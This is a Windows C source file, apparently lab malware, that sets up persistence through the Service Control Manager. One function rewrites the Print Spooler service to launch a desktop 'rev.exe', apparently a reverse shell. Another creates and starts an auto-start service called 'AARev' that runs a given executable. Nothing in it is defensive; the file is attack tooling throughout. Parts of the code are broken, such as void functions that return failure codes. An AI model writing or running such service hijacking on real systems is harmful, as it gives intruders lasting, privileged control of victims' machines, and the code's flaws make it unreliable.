#include <windows.h>
#include <tchar.h>
#include <strsafe.h>

#pragma comment(lib, "advapi32.lib")

#define SVCNAME TEXT("SvcName")


void modifyService(wchar_t* destFileLocation){
    SC_HANDLE schSCManager;
    SC_HANDLE schService;
    char szSvcName[256] = "Spooler";

    // get handle to the scm db
    schSCManager = OpenSCManager(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if(schSCManager == NULL) {
        printf("OpenSCManager failed: %d\n", GetLastError());
        return EXIT_FAILURE;
    }

    schService = OpenService(schSCManager, szSvcName, SERVICE_CHANGE_CONFIG);
    if(schService == NULL) {
        printf("OpenService failed: %d\n", GetLastError());
        return EXIT_FAILURE;
    }

    if(!ChangeServiceConfigW(schService, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE, L"C:\\Users\\lab\\Desktop\\rev.exe", NULL, NULL, NULL, NULL, NULL, NULL)) {
        printf("ChangeServiceConfigW failed: %d\n", GetLastError());
    }

    CloseServiceHandle(schService);
    CloseServiceHandle(schSCManager);
}

void createService(char* mbsDestFileLocation){
    SC_HANDLE schSCManager;
    SC_HANDLE schService;
    // char szPath[MAX_PATH] = "\"C:\\Users\\test\\Desktop\\rev.exe\"";
    char szSvcName[256] = "AARev";

    // get handle to the scm db
    schSCManager = OpenSCManager(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if(schSCManager == NULL) {
        printf("OpenSCManager failed: %d\n", GetLastError());
        return EXIT_FAILURE;
    }

    // create the service
    schService = CreateServiceA(
        schSCManager,
        szSvcName,
        szSvcName,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_NORMAL,
        mbsDestFileLocation,
        NULL,
        NULL,
        NULL,
        NULL,
        NULL);

    if(schService == NULL){
        printf("CreateService failed: %d\n", GetLastError()); 
        CloseServiceHandle(schService);
        CloseServiceHandle(schSCManager);
        return EXIT_FAILURE;
    } else { // start the service if the service creation succeeded
        if(!StartServiceA(schService, 0, NULL)){
            CloseServiceHandle(schService);
            CloseServiceHandle(schSCManager);
            return EXIT_FAILURE;
        }
    }

    CloseServiceHandle(schService);
    CloseServiceHandle(schSCManager);
}